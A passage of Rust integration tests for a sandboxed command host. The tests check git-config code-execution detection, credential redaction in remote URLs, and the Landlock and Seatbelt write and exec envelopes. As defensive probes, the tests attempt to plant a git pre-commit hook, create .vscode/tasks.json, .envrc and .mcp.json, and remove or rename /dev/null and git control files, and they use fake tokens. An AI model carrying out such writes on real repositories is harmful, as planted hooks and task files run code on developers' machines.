    let (_, d) = h.run(json!({ "argv": argv, "cwd": r.join("mirror") }));
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    assert_eq!(text(&h.read_all(&d["stdout"])), "only\n");
    h.close();
}

/// The reason for a nearest `.git` in which the host saw no repository, as docs/PROTOCOL.md's `repoConfigRunsCode`.
const NOT_SEEN: &str = "the host could not see a repository in the nearest .git, so git may use another one's config";

/// Git may use a repository kept under `.git/modules` or `.git/worktrees`, so a call that starts there asks: by its
/// cwd or a `-C`, through a symlink, in a nested repository, and in any case where the file system has none.
#[test]
fn a_call_that_starts_under_a_repositorys_modules_or_worktrees_says_the_config_runs_code() {
    let (_d, r) = root();
    for repo in [".", "sub"] {
        assert!(Command::new("git").args(["init", "-q", repo]).current_dir(&r).status().unwrap().success());
    }
    let kept = [".git/modules/m", ".git/worktrees/w", "sub/.git/modules/m", "sub/.git/worktrees/w"];
    for k in kept {
        bare_with_a_key(&r.join(k), &r.join("alias-ran"));
    }
    std::os::unix::fs::symlink(r.join(".git/modules/m"), r.join("link")).unwrap();
    // Below a nearer `.git` than the one that holds `modules` or `worktrees`: a repository's, and an empty directory.
    for n in [".git/modules/n", ".git/worktrees/n"] {
        std::fs::create_dir_all(r.join(n)).unwrap();
        assert!(Command::new("git").args(["init", "-q"]).current_dir(r.join(n)).status().unwrap().success());
        bare_with_a_key(&r.join(n).join("inner"), &r.join("alias-ran"));
    }
    std::fs::create_dir_all(r.join(".git/modules/m/sub/.git")).unwrap();
    std::os::unix::fs::symlink(r.join(".git/modules/n/inner"), r.join("deep")).unwrap();
    let mut starts = kept.to_vec();
    starts.extend([".git/modules", ".git/modules/m/objects", "link", "link/refs", "deep"]);
    starts.extend([".git/modules/n", ".git/modules/n/inner", ".git/worktrees/n/inner", ".git/modules/m/sub"]);
    if cfg!(target_os = "macos") {
        starts.extend([".GIT/Modules/m", ".git/WORKTREES/w", ".GIT/Modules/n/inner", ".git/WORKTREES/N/Inner"]);
    }
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let why = "the call starts inside .git/modules or .git/worktrees, where git may use another repository's config";
    for s in starts {
        for args in [
            json!({ "argv": ["git", "status"], "cwd": r.join(s) }),
            json!({ "argv": ["git", "-C", s, "status"], "cwd": r, "repoArg": 2 }),
        ] {
            let f = h.ok("spawn", args);
            assert_eq!(f["repoConfigRunsCode"], true, "{s}: {f}");
            // The one start whose nearest `.git` is an empty directory has that reason too.
            let want = if s == ".git/modules/m/sub" { json!([why, NOT_SEEN]) } else { json!([why]) };
            assert_eq!(f["repo"]["reasons"], want, "{s}: {f}");
        }
    }
    // The two names count only as a pair, one directly in the other.
    for d in ["modules/x", "sub/worktrees", ".git/objects/modules"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    for s in [".", ".git", ".git/objects", "sub", "sub/.git", "modules/x", "sub/worktrees", ".git/objects/modules"] {
        let f = h.ok("spawn", json!({ "argv": ["git", "status"], "cwd": r.join(s) }));
        assert_eq!(f["repoConfigRunsCode"], false, "{s}: {f}");
    }
    h.close();
}

/// A repository git made is seen as one, in each form git gives a `.git`: its own directory, a linked worktree's file, a
/// submodule's file, a detached `HEAD`.
#[test]
fn a_repository_git_made_is_seen_in_every_form_its_dot_git_has() {
    let (_d, r) = root();
    let git = |args: &[&str]| {
        let ok = Command::new("git").args(ID).args(args).current_dir(&r).status().unwrap().success();
        assert!(ok, "git {args:?}");
    };
    for repo in ["m", "o"] {
        git(&["init", "-q", repo]);
        git(&["-C", repo, "commit", "-q", "--allow-empty", "-m", "first"]);
    }
    let from = r.join("o");
    git(&["-C", "m", "-c", "protocol.file.allow=always", "submodule", "--quiet", "add", from.to_str().unwrap(), "sub"]);
    git(&["-C", "m", "worktree", "add", "-q", "../w"]);
    git(&["-C", "o", "checkout", "-q", "--detach"]);
    assert!(r.join("w/.git").is_file() && r.join("m/sub/.git").is_file());
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for s in ["m", "w", "m/sub", "o", "m/.git"] {
        let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r.join(s) }));
        assert_eq!(f["repoConfigRunsCode"], false, "{s}: {f}");
        assert_eq!(f["repo"]["reasons"], json!([]), "{s}: {f}");
        assert_ne!(f["repo"]["remotesWhy"], NOT_SEEN, "{s}: {f}");
    }
    h.close();
}

/// The host reads a repository's config by git's own grammar; a file git would refuse is not read, so the facts say it
/// runs code and the call asks.
#[test]
fn a_config_git_would_refuse_says_the_config_runs_code() {
    let (_d, r) = root();
    assert!(Command::new("git").args(["init", "-q"]).current_dir(&r).status().unwrap().success());
    let cfg = r.join(".git/config");
    let mut text = std::fs::read_to_string(&cfg).unwrap();
    text.push_str("[core]\n\tk = \"open\n");
    std::fs::write(&cfg, text).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
    assert_eq!(f["repoConfigRunsCode"], true, "{f}");
    assert!(f["repo"]["reasons"][0].as_str().unwrap().contains("is not a config git reads"), "{f}");
    h.close();
}

/// A reason names a key, and a subsection only when it is plain characters: no part of a URL one is written as is
/// anywhere in the answer.
#[test]
fn no_part_of_a_subsection_that_is_a_url_reaches_the_facts() {
    for (header, line, shown) in [
        ("url \"https://USER:PART@h.example/\"", "insteadOf = https://github.com/", "url.*.insteadof"),
        ("credential \"https://USER:PART@h.example\"", "helper = PART", "credential.*.helper"),
        ("remote \"https://USER:PART@h.example/r\"", "uploadpack = PART", "remote.*.uploadpack"),
        ("includeIf \"hasconfig:remote.*.url:https://USER:PART@h.example/**\"", "path = ~/PART", "includeif.*.path"),
    ] {
        let (_d, r) = root();
        std::fs::create_dir(r.join(".git")).unwrap();
        std::fs::write(r.join(".git/config"), format!("[{header}]\n\t{line}\n")).unwrap();
        let mut h = Host::start();
        h.ok("configure", json!({ "roots": [r], "sandbox": false }));
        let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
        assert_eq!(f["repoConfigRunsCode"], true, "{f}");
        assert!(f["repo"]["reasons"][0].as_str().unwrap().starts_with(shown), "{f}");
        let all = f.to_string().to_lowercase();
        for part in ["user:", "part", "h.example"] {
            assert!(!all.contains(part), "{shown}: {f}");
        }
        h.close();
    }
}

#[test]
fn a_plain_repository_runs_no_code_and_a_plain_directory_is_no_repository() {
    let (_d, r) = root();
    assert!(Command::new("git").args(["init", "-q"]).current_dir(&r).status().unwrap().success());
    let (_e, plain) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r, plain] }));
    assert_eq!(h.ok("spawn", json!({ "argv": ["true"], "cwd": r }))["repoConfigRunsCode"], false);
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": plain }));
    // No repository encloses cwd, so no repository config runs code: false, not null (null is "could not tell").
    assert_eq!(f["repoConfigRunsCode"], false);
    assert_eq!(f["repo"], Value::Null);
    h.close();
}

// --- the repository's remotes, by name, host and canonical target (window-ml PROGRAM_MANIFEST.md, "Resources") ---

#[test]
fn spawn_reports_each_remote_by_name_host_and_target_and_never_its_url() {
    let (_d, r) = root();
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(&r).status().unwrap().success());
    git(&["init", "-q"]);
    git(&["remote", "add", "origin", "git@github.com:Me/Proj.git"]);
    git(&["remote", "add", "fork", "https://GitLab.example/Them/proj"]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
    assert_eq!(
        f["repo"]["remotes"],
        json!([
            { "name": "origin", "host": "github.com", "target": "me/proj" },
            { "name": "fork", "host": "gitlab.example", "target": "them/proj" },
        ]),
        "{f}"
    );
    assert_eq!(f["repo"].get("remotesWhy"), None);
    h.close();
}

#[test]
fn a_remote_url_with_a_token_nulls_the_remotes_and_no_byte_of_it_reaches_the_facts() {
    let (_d, r) = root();
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(&r).status().unwrap().success());
    git(&["init", "-q"]);
    git(&["remote", "add", "origin", "https://x-access-token:SECRET123@github.com/o/r.git"]);
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
    assert_eq!(f["repo"]["remotes"], Value::Null, "{f}");
    assert_eq!(f["repo"]["remotesWhy"], "remote origin's URL carries credentials");
    let all = f.to_string();
    for leak in ["SECRET123", "x-access-token", "https://"] {
        assert!(!all.contains(leak), "{leak} in {all}");
    }
    h.close();
}

#[test]
fn a_repository_with_no_remote_reports_an_empty_list() {
    let (_d, r) = root();
    assert!(Command::new("git").args(["init", "-q"]).current_dir(&r).status().unwrap().success());
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    assert_eq!(h.ok("spawn", json!({ "argv": ["true"], "cwd": r }))["repo"]["remotes"], json!([]));
    h.close();
}

#[test]
fn a_walked_argument_or_cwd_reports_the_secrets_beneath_it() {
    let (_d, r) = root();
    std::fs::create_dir_all(r.join("src/conf")).unwrap();
    std::fs::write(r.join("src/conf/.env"), "K=V").unwrap();
    std::fs::create_dir_all(r.join("docs")).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = h.ok(
        "spawn",
        json!({ "argv": ["ls", "-R", "src", "docs"], "cwd": r, "walkCwd": true,
                "pathArgs": [{ "arg": 2, "walk": true }, { "arg": 3, "walk": true }] }),
    );
    assert_eq!(f["paths"][0]["containsSecret"], true);
    assert_eq!(f["paths"][1]["containsSecret"], false);
    assert_eq!(f["cwd"]["containsSecret"], true);
    let f = h.ok("spawn", json!({ "argv": ["cat", "docs"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert!(f["paths"][0].get("containsSecret").is_none(), "only a walked argument is walked");
    h.close();
}

#[test]
fn a_symlink_argument_reports_the_link_and_both_ends_must_be_in_a_root() {
    let (_d, r) = root();
    let (_o, out) = root();
    std::fs::create_dir_all(r.join("src/gen")).unwrap();
    std::os::unix::fs::symlink(r.join("src/gen"), r.join("top")).unwrap();
    std::os::unix::fs::symlink(r.join("src/gen"), out.join("in")).unwrap();
    std::os::unix::fs::symlink(r.join("src/gen"), r.join(".env")).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let spawn =
        |h: &mut Host, a: &str| h.ok("spawn", json!({ "argv": ["rm", a], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    let f = spawn(&mut h, "top");
    // rm removes the link /top, a top-level name, though its target is nested: the worker places both.
    assert_eq!(f["paths"][0]["path"], json!(r.join("src/gen")));
    assert_eq!(f["paths"][0]["link"], json!(r.join("top")));
    assert_eq!(f["paths"][0]["inRoot"], true);
    let f = spawn(&mut h, out.join("in").to_str().unwrap());
    assert_eq!(f["paths"][0]["inRoot"], false, "a link outside the roots to a target inside them");
    assert_eq!(spawn(&mut h, ".env")["paths"][0]["secret"], true, "a link named like a secret");
    assert!(spawn(&mut h, "src/gen")["paths"][0].get("link").is_none(), "not a link");
    h.close();
}

#[test]
fn env_free_is_true_only_for_the_free_list() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let f = |h: &mut Host, env: Value| {
        h.ok("spawn", json!({ "argv": ["true"], "cwd": r, "env": env }))["env"]["free"].clone()
    };
    assert_eq!(f(&mut h, json!({ "LC_ALL": "C", "TZ": "UTC" })), true);
    assert_eq!(f(&mut h, json!({ "RUST_LOG": "debug" })), false);
    h.close();
}

#[test]
fn a_protected_path_created_during_the_call_is_denied_on_macos_and_a_known_gap_on_linux() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    // NO envelope: today's floor. On Linux that is bubblewrap alone, whose read-only binds cover only
    // what exists when the call starts — the gap this test pins stays open by design (see the sibling
    // under write: "roots", and docs/SANDBOX.md).
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", "mkdir -p .vscode && echo x > .vscode/tasks.json"], "cwd": r }));
    let created = r.join(".vscode/tasks.json").exists();
    if cfg!(target_os = "macos") {
        // Seatbelt's regex covers a path that did not exist when the call started.
        assert_ne!(d["code"], 0, "{d}");
        assert!(!created, "a protected path created during the call must not appear");
    } else {
        assert_eq!(d["code"], 0, "{d}");
        assert!(created, "the Linux gap documented in SANDBOX.md has closed; flip this test and the doc");
    }
    h.close();
}

// --- the sandbox envelope: `write` and `exec` on start/pipe, applied and reported ---

/// spawn + start with an `envelope` + done.
fn run_envelope(h: &mut Host, args: Value, envelope: Value) -> (Value, Value) {
    let facts = h.ok("spawn", args);
    let id = facts["id"].as_str().unwrap().to_string();
    h.ok("start", json!({ "id": id, "envelope": envelope }));
    let d = h.done(&id);
    (facts, d)
}

/// `hello.sandbox.landlockAbi`, as a number (Some) or null (None).
fn landlock_abi(h: &mut Host) -> Option<i64> {
    let v = h.ok("hello", json!({}))["sandbox"]["landlockAbi"].clone();
    v.as_i64()
}

#[test]
fn write_none_lets_the_call_write_only_its_temp_dir() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = run_envelope(
        &mut h,
        json!({ "argv": ["sh", "-c", "touch inside"], "cwd": r }),
        json!({ "write": "none", "exec": "any" }),
    );
    assert_ne!(d["code"], 0, "write: none still wrote the root: {d}");
    assert!(!r.join("inside").exists());
    let (_, d) = run_envelope(
        &mut h,
        json!({ "argv": ["sh", "-c", "echo x > \"$TMPDIR/t\" && cat \"$TMPDIR/t\""], "cwd": r }),
        json!({ "write": "none", "exec": "any" }),
    );
    assert_eq!(d["code"], 0, "write: none must keep $TMPDIR: {}", text(&h.read_all(&d["stderr"])));
    assert_eq!(d["envelope"], json!({ "write": "none", "exec": "any" }), "done reports what was applied");
    h.close();
}

#[test]
fn exec_program_only_lets_the_call_run_only_its_program() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    std::fs::create_dir(r.join("work")).unwrap();
    // `sh` runs; `ls` is not in the exec set, so `sh -c ls` cannot exec it. Writes go in an EXISTING
    // directory, because write: "roots" is name-immutable at the top level.
    let (_, d) = run_envelope(
        &mut h,
        json!({ "argv": ["sh", "-c", "echo ran > work/out.txt"], "cwd": r }),
        json!({ "write": "roots", "exec": "program-only" }),
    );
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    assert!(r.join("work/out.txt").exists());
    let (_, d) = run_envelope(
        &mut h,
        json!({ "argv": ["sh", "-c", "ls >/dev/null"], "cwd": r }),
        json!({ "write": "roots", "exec": "program-only" }),
    );
    assert_ne!(d["code"], 0, "program-only still exec'd ls: {d}");
    assert_eq!(d["envelope"], json!({ "write": "roots", "exec": "program-only" }));
    h.close();
}

// --- /dev/null: writable under every envelope, and nothing else in /dev ---

/// The envelopes a call may ask for, each of which Landlock holds on Linux. Today's write floor under a program-only
/// exec is a credentialed call\'s alone, and has its row with those.
const NARROWED: [(&str, &str); 4] =
    [("roots", "any"), ("roots", "program-only"), ("none", "any"), ("none", "program-only")];

/// Whether this machine holds a narrowed envelope, which CI must.
fn holds_envelopes(h: &mut Host) -> bool {
    let holds = h.sandbox_available() && (cfg!(target_os = "macos") || landlock_abi(h).is_some());
    let required = std::env::var("WMLHOST_REQUIRE_SANDBOX").as_deref() == Ok("1");
    assert!(holds || !required, "WMLHOST_REQUIRE_SANDBOX set, but no Landlock holds an envelope here");
    if !holds {
        eprintln!("no narrowed envelope can be held here; the row is not checked");
    }
    holds
}

#[test]
fn dev_null_is_written_and_read_under_every_envelope() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !holds_envelopes(&mut h) {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    // bash's own redirections, so the script runs where no other program may.
    let script = "echo x >/dev/null && echo wrote\n\
                  echo x >>/dev/null && echo appended\n\
                  exec 3<>/dev/null && echo both\n\
                  read -r l </dev/null; echo \"read=$? [$l]\"";
    for (write, exec) in NARROWED {
        let args = json!({ "argv": ["bash", "-c", script], "cwd": r });
        let (_, d) = run_envelope(&mut h, args, json!({ "write": write, "exec": exec }));
        let out = text(&h.read_all(&d["stdout"]));
        assert_eq!(out, "wrote\nappended\nboth\nread=1 []\n", "{write}, {exec}: {}", err_of(&mut h, &d));
    }
    h.close();
}

/// A call's stderr, empty when it wrote none.
fn err_of(h: &mut Host, d: &Value) -> String {
    if d["stderr"]["ptr"].is_string() { text(&h.read_all(&d["stderr"])) } else { String::new() }
}

#[test]
fn nothing_else_in_dev_is_written_created_removed_or_renamed() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !holds_envelopes(&mut h) {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let script = "for f in /dev/zero /dev/random /dev/wmlhost-new /dev/null/x; do\n\
                    (echo x >$f) 2>/dev/null; echo \"$f=$?\"\n\
                  done";
    for (write, exec) in NARROWED {
        let args = json!({ "argv": ["bash", "-c", script], "cwd": r });
        let (_, d) = run_envelope(&mut h, args, json!({ "write": write, "exec": exec }));
        let out = text(&h.read_all(&d["stdout"]));
        assert_eq!(out, "/dev/zero=1\n/dev/random=1\n/dev/wmlhost-new=1\n/dev/null/x=1\n", "{write}, {exec}");
    }
    // The names themselves, which on Linux are entries of the call's own /dev.
    if cfg!(target_os = "linux") {
        let script = "rm -f /dev/null; echo rm=$?; mv /dev/null /dev/moved; echo mv=$?; ln /dev/null /dev/linked; \
                      echo ln=$?; mkdir /dev/dir; echo mkdir=$?; [ -c /dev/null ] && echo still";
        for write in ["roots", "none"] {
            let args = json!({ "argv": ["bash", "-c", script], "cwd": r });
            let (_, d) = run_envelope(&mut h, args, json!({ "write": write, "exec": "any" }));
            let out = text(&h.read_all(&d["stdout"]));
            assert_eq!(out, "rm=1\nmv=1\nln=1\nmkdir=1\nstill\n", "{write}: {}", err_of(&mut h, &d));
        }
    }
    h.close();
}

/// Four opens of each named file, one line an open: `<n> read=<status> [<line>]`, then `write`, `append` and `both`. The
/// messages go to stderr. bash's own redirections, so it runs where no other program may.
const OPENS: &str = "n=0; for f in \"$@\"; do n=$((n+1))\n\
                       l=; { read -r l <\"$f\"; } ; echo \"$n read=$? [$l]\"\n\
                       (echo NEW >\"$f\"); echo \"$n write=$?\"\n\
                       (echo NEW >>\"$f\"); echo \"$n append=$?\"\n\
                       (exec 3<>\"$f\"); echo \"$n both=$?\"\n\
                     done";

/// On Linux a held file is a bind of `/dev/null`, the node the floor makes writable. The bind is `nodev`, so no open of
/// it succeeds; and whatever an open did, the file's own bytes are what must neither change nor be read. The fourth file
/// is held by nothing: it reads under every envelope and is written wherever the envelope writes the root.
#[test]
fn a_held_file_is_neither_changed_nor_read_through_the_node_that_stands_in_for_it() {
    let (_d, r) = root();
    let (_e, home) = root();
    let held = [r.join(".env"), r.join("hidden.txt"), home.join(".netrc")];
    let free = r.join("free.txt");
    for f in &held {
        std::fs::write(f, "KEPT-BYTES\n").unwrap();
    }
    let quoted: Vec<String> = held.iter().chain([&free]).map(|f| format!("'{}'", f.display())).collect();
    let (_b, bin) = fake_program("gh", &format!("set -- {}\n{OPENS}", quoted.join(" ")));
    let mut h = Host::start_with_env(&[("HOME", home.to_str().unwrap())]);
    if !holds_envelopes(&mut h) {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let hide = json!([{ "id": "h1", "effect": "hide", "pattern": r.join("hidden.txt") }]);
    let bash = json!({ "argv": ["bash", "-c", OPENS, "bash", held[0], held[1], held[2], free], "cwd": r,
                       "hideList": hide, "pathArgs": [] });
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let gh = json!({ "argv": ["gh", "api", "/x"], "cwd": r, "hideList": hide, "credential": cred });
    // Each envelope a call may ask for, the floor with none, and a credentialed call, which writes the roots.
    let mut calls = vec![("no envelope".to_string(), &bash, None, true), ("credentialed".to_string(), &gh, None, true)];
    for (write, exec) in NARROWED {
        let envelope = json!({ "write": write, "exec": exec });
        calls.push((format!("{write}, {exec}"), &bash, Some(envelope), write == "roots"));
    }
    for (name, args, envelope, writes) in calls {
        std::fs::write(&free, "FREE-BYTES\n").unwrap();
        let (_, d) = match envelope {
            Some(e) => run_envelope(&mut h, args.clone(), e),
            None => h.run(args.clone()),
        };
        let (out, err) = (text(&h.read_all(&d["stdout"])), err_of(&mut h, &d));
        let w = if writes { 0 } else { 1 };
        let mut want: String =
            (1..=3).map(|n| format!("{n} read=1 []\n{n} write=1\n{n} append=1\n{n} both=1\n")).collect();
        want += &format!("4 read=0 [FREE-BYTES]\n4 write={w}\n4 append={w}\n4 both={w}\n");
        assert_eq!(out, want, "{name}: {err}");
        for f in &held {
            assert_eq!(std::fs::read(f).unwrap(), b"KEPT-BYTES\n", "{name}: {}: {err}", f.display());
        }
        let after = if writes { "NEW\nNEW\n" } else { "FREE-BYTES\n" };
        assert_eq!(std::fs::read_to_string(&free).unwrap(), after, "{name}: {err}");
        if cfg!(target_os = "linux") {
            for f in &held {
                let refused = format!("{}: Permission denied", f.display());
                assert_eq!(err.matches(&refused).count(), 4, "{name}: {err}");
            }
        }
    }
    h.close();
}

#[test]
fn an_absent_envelope_is_todays_floor_and_done_says_so() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let (facts, d) = h.run(json!({ "argv": ["touch", "inside"], "cwd": r }));
    assert_eq!(facts["sandboxed"], true);
    assert_eq!(d["code"], 0, "{d}");
    assert!(r.join("inside").exists(), "no envelope keeps today's write");
    assert_eq!(
        d["envelope"],
        json!({ "write": "today", "exec": "any" }),
        "done reports the floor as \"today\" when the worker sent none, never \"roots\""
    );
    h.close();
}

#[test]
fn a_malformed_envelope_is_bad_request_and_never_todays_floor() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    for bad in [
        json!({ "write": "all", "exec": "any" }),
        json!({ "write": "today", "exec": "any" }), // "today" is the host's name for the floor, not a worker's
        json!({ "write": "roots", "exec": 7 }),
        json!({ "write": "roots", "exec": "any", "extra": 1 }),
        json!({ "write": "roots" }),
        json!({ "exec": "any" }),
        json!("roots"),
    ] {
        let facts = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }));
        let id = facts["id"].as_str().unwrap();
        let e = h.call("start", json!({ "id": id, "envelope": bad })).unwrap_err();
        assert_eq!(e.0, "BadRequest", "envelope {bad} was not refused: {e:?}");
        // the call is consumed by the failed start and never ran
        assert!(h.call("status", json!({})).is_ok(), "host still answers after a refused start");
    }
    // a pipe with a wrong-length envelopes array is the same
    let a = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }))["id"].as_str().unwrap().to_string();
    let b = h.ok("spawn", json!({ "argv": ["true"], "cwd": r }))["id"].as_str().unwrap().to_string();
    let e = h.call("pipe", json!({ "ids": [a, b], "envelopes": [{ "write": "roots", "exec": "any" }] })).unwrap_err();
    assert_eq!(e.0, "BadRequest", "{e:?}");
    h.close();
}

#[test]
fn hello_reports_the_landlock_abi_or_null() {
    let mut h = Host::start();
    let v = h.ok("hello", json!({}));
    let abi = &v["sandbox"]["landlockAbi"];
    assert!(abi.is_null() || abi.as_i64().is_some_and(|n| n > 0), "landlockAbi is a positive number or null: {v}");
    if cfg!(target_os = "linux") {
        if std::env::var("WMLHOST_REQUIRE_SANDBOX").as_deref() == Ok("1") {
            assert!(
                abi.as_i64().is_some_and(|n| n > 0),
                "CI requires Landlock, so landlockAbi must be a number (a dead ABI probe reports null): {v}"
            );
        } else {
            eprintln!("linux landlockAbi: {abi}");
        }
    }
    h.close();
}

// --- write: "roots" is NAME-IMMUTABLE at the top level of every root ---

/// Runs `script` under `write: "roots"` and returns the `done`.
fn roots_envelope(h: &mut Host, r: &Path, script: &str) -> Value {
    run_envelope(h, json!({ "argv": ["sh", "-c", script], "cwd": r }), json!({ "write": "roots", "exec": "any" })).1
}

#[test]
fn write_roots_starts_in_a_root_that_holds_files_and_symlinks() {
    let (_d, r) = root();
    std::fs::write(r.join("README.md"), "x").unwrap();
    std::fs::write(r.join(".mcp.json"), "{}").unwrap();
    std::fs::create_dir(r.join(".git")).unwrap();
    std::fs::write(r.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
    std::os::unix::fs::symlink(r.join("README.md"), r.join("link")).unwrap();
    std::os::unix::fs::symlink(r.join("nowhere"), r.join("stale")).unwrap();
    std::fs::create_dir(r.join("work")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        let d = roots_envelope(&mut h, &r, "true");
        assert_eq!(d["error"]["code"], "SandboxFailed", "without Landlock, write: roots is refused, not run wide: {d}");
        return h.close();
    }
    // A file child, a .git file child and two symlinks must not break the ruleset (a directory-only
    // right on a file is a hard Landlock error; a symlink is never granted).
    let d = roots_envelope(&mut h, &r, "echo x > work/out && echo y >> README.md");
    assert_eq!(d["code"], 0, "{}", text(&h.read_all(&d["stderr"])));
    assert!(r.join("work/out").exists());
    assert_eq!(
        std::fs::read_to_string(r.join("README.md")).unwrap(),
        "xy\n",
        "an existing top-level file stays editable"
    );
    h.close();
}

#[test]
fn write_roots_withholds_make_reg_so_envrc_and_mcp_json_cannot_appear() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    for name in [".envrc", ".mcp.json"] {
        let d = roots_envelope(&mut h, &r, &format!("echo x > {name}"));
        assert_ne!(d["code"], 0, "write: roots created {name}: {d}");
        assert!(!r.join(name).exists(), "{name} appeared");
    }
    h.close();
}

#[test]
fn write_roots_holds_every_existing_protected_name_read_only() {
    // Enumerates the sandbox's own list. Each name exists as a file (`.git/hooks` as a directory); appending to it in
    // place is what the root's Landlock WriteFile|Truncate allows, so on Linux only the read-only re-bind stops it.
    let (_d, r) = root();
    std::fs::create_dir_all(r.join(".git/hooks")).unwrap();
    std::fs::create_dir(r.join(".config")).unwrap();
    let rels: Vec<String> = window_ml_host::sandbox::protected_rels().collect();
    for rel in &rels {
        if rel != ".git/hooks" {
            std::fs::write(r.join(rel), "kept\n").unwrap();
        }
    }
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    for rel in &rels {
        if rel == ".git/hooks" {
            let d = roots_envelope(&mut h, &r, "echo x > .git/hooks/pre-commit");
            assert_ne!(d["code"], 0, "write: roots created a hook: {d}");
            assert!(!r.join(".git/hooks/pre-commit").exists(), "a hook appeared");
            continue;
        }
        let d = roots_envelope(&mut h, &r, &format!("echo x >> {rel}"));
        assert_ne!(d["code"], 0, "write: roots appended to {rel}: {d}");
        assert_eq!(std::fs::read_to_string(r.join(rel)).unwrap(), "kept\n", "{rel} was written in place");
    }
    h.close();
}

/// A committer for a test's own repositories.
const ID: [&str; 6] = ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"];

/// `.git/commondir` and `.git/config.worktree`, existing when the call starts, are not written, removed or replaced,
/// under today's floor and under `write: "roots"`, and a commit in that repository still works.
#[test]
fn the_files_that_say_which_configuration_git_reads_are_read_only_and_a_commit_still_works() {
    let (_d, r) = root();
    let git = |args: &[&str]| {
        let ok = Command::new("git").args(ID).args(args).current_dir(&r).status().unwrap().success();
        assert!(ok, "git {args:?}");
    };
    git(&["init", "-q"]);
    git(&["commit", "-q", "--allow-empty", "-m", "first"]);
    git(&["config", "extensions.worktreeConfig", "true"]);
    // `.` is the git directory itself, so the repository reads as it did.
    let held = [(".git/commondir", ".\n"), (".git/config.worktree", "[wml]\n\tprobe = kept\n")];
    for (rel, body) in held {
        std::fs::write(r.join(rel), body).unwrap();
    }
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        let mut run = |argv: Value| {
            let args = json!({ "argv": argv, "cwd": r });
            if roots { run_envelope(&mut h, args, json!({ "write": "roots", "exec": "any" })).1 } else { h.run(args).1 }
        };
        for (rel, body) in held {
            for script in [
                format!("echo x >> {rel}"),
                format!("rm -f {rel}"),
                format!("echo x > .git/other && mv -f .git/other {rel}"),
                format!("mv {rel} .git/other"),
            ] {
                let d = run(json!(["sh", "-c", script]));
                assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
                assert_eq!(std::fs::read_to_string(r.join(rel)).unwrap(), body, "{script} (roots: {roots})");
                assert_eq!(d["protectedChanged"], json!([]), "{script} (roots: {roots})");
            }
        }
        std::fs::write(r.join("a"), format!("{roots}")).unwrap();
        let d = run(json!(["git", "add", "a"]));
        assert_eq!(d["code"], 0, "git add (roots: {roots}): {d}");
        let commit: Vec<&str> = ["git"].into_iter().chain(ID).chain(["commit", "-q", "-m", "next"]).collect();
        let d = run(json!(commit));
        assert_eq!(d["code"], 0, "git commit (roots: {roots}): {d}");
    }
    h.close();
}

/// The same two names, absent when the call starts. macOS refuses their creation. On Linux it is reported, as it is for
/// an absent `.git/config`: a bind needs a file to hold, and `.git` takes new files so that git can work.
#[test]
